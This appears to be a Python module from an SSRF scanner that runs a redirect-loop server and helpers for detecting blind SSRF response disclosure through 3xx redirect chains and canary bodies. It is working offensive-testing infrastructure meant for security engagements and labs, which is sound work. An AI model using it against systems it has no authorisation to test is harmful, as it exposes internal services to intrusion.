"""HTTP redirect-loop oracle for blind SSRF response disclosure.

The technique (Searchlight Cyber, 2025) makes an application follow a chain
of redirects whose status codes climb through the 3xx range (302..310) and
ends at a unique canary body. Some clients/applications that suppress normal
SSRF responses fall into an error path that returns the full redirect chain
and final body. This module supplies the loop server and pure URL/body helpers;
the SSRF scanner does the target probing.

Run a standalone loop server for live engagements:
    python -m core.redirect_loop --host 0.0.0.0 --port 8570 --public-url https://loop.example
"""

from __future__ import annotations

import argparse
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlparse


CANARY_PREFIX = "SSRF_REDIRECT_LOOP_CANARY_"


def loop_canary(tag: str) -> str:
    return f"{CANARY_PREFIX}{tag}"


def make_loop_url(base: str, tag: str, hops: int = 9) -> str:
    """Build the entry URL for one path-tagged redirect loop."""
    base = str(base or "").strip().rstrip("/")
    tag = str(tag or "").strip()
    if not base or not tag:
        return ""
    return f"{base}/loop/{tag}?n=0&hops={int(hops)}"


def loop_disclosure(body: str, tag: str) -> str:
    """Name what the target leaked: final body canary, redirect chain, or ''."""
    text = str(body or "")
    if not text:
        return ""
    if loop_canary(tag) in text:
        return "final body canary"
    if f"/loop/{tag}" in text and any(
            f"HTTP/1.1 {status}" in text or f"HTTP/1.0 {status}" in text
            for status in range(305, 311)):
        return "redirect chain"
    return ""


class _LoopHandler(BaseHTTPRequestHandler):
    server_version = "redirect-loop/1.0"

    def log_message(self, *args):
        pass

    def _send(self, status: int, body: str, headers: dict | None = None):
        data = body.encode("utf-8", errors="replace")
        self.send_response(status)
        self.send_header("Content-Type", "text/plain; charset=utf-8")
        self.send_header("Content-Length", str(len(data)))
        for key, value in (headers or {}).items():
            self.send_header(key, value)
        self.end_headers()
        try:
            self.wfile.write(data)
        except OSError:
            pass

    def do_GET(self):  # noqa: N802
        parsed = urlparse(self.path)
        if parsed.path == "/health":
            self._send(200, "ok")
            return
        parts = [part for part in parsed.path.split("/") if part]
        if len(parts) != 2 or parts[0] != "loop":
            self._send(404, "not found")
            return
        tag = parts[1]
        query = parse_qs(parsed.query)
        try:
            n = int((query.get("n") or ["0"])[0])
            hops = int((query.get("hops") or ["9"])[0])
        except (TypeError, ValueError):
            n, hops = 0, 9
        hops = max(1, min(hops, 20))
        with getattr(self.server, "hits_lock", threading.Lock()):
            getattr(self.server, "hits", []).append(
                {"tag": tag, "n": n, "path": self.path})
        if n >= hops:
            self._send(200, loop_canary(tag))
            return
        status = 301 + n + 1  # 302..310 across the loop
        location = f"/loop/{tag}?n={n + 1}&hops={hops}"
        # 304 is defined to carry no body; a body breaks strict HTTP clients.
        body = "" if status == 304 else f"redirect {n + 1}"
        self._send(status, body, {"Location": location})


class RedirectLoopServer:
    """In-process loop server for labs and self-hosted oracle use."""

    def __init__(self, host: str = "127.0.0.1", port: int = 0):
        self.httpd = ThreadingHTTPServer((host, int(port)), _LoopHandler)
        self.httpd.hits = []
        self.httpd.hits_lock = threading.Lock()
        self.thread = threading.Thread(
            target=self.httpd.serve_forever, daemon=True)

    @property
    def port(self) -> int:
        return int(self.httpd.server_address[1])

    @property
    def base_url(self) -> str:
        host = str(self.httpd.server_address[0])
        if host in ("0.0.0.0", "::"):
            host = "127.0.0.1"
        return f"http://{host}:{self.port}"

    @property
    def hits(self) -> list:
        return list(getattr(self.httpd, "hits", []))

    def start(self) -> "RedirectLoopServer":
        self.thread.start()
        return self

    def stop(self) -> None:
        try:
            self.httpd.shutdown()
        finally:
            self.httpd.server_close()


def main(argv=None) -> int:
    parser = argparse.ArgumentParser(description="SSRF redirect-loop server")
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", type=int, default=8570)
    parser.add_argument("--public-url", default="",
                        help="URL printed for use as redirect_loop_base")
    args = parser.parse_args(argv)
    server = RedirectLoopServer(args.host, args.port)
    base = args.public_url.rstrip("/") or server.base_url
    print(f"redirect loop server listening on {base}", flush=True)
    try:
        server.httpd.serve_forever()
    except KeyboardInterrupt:
        pass
    finally:
        server.httpd.server_close()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
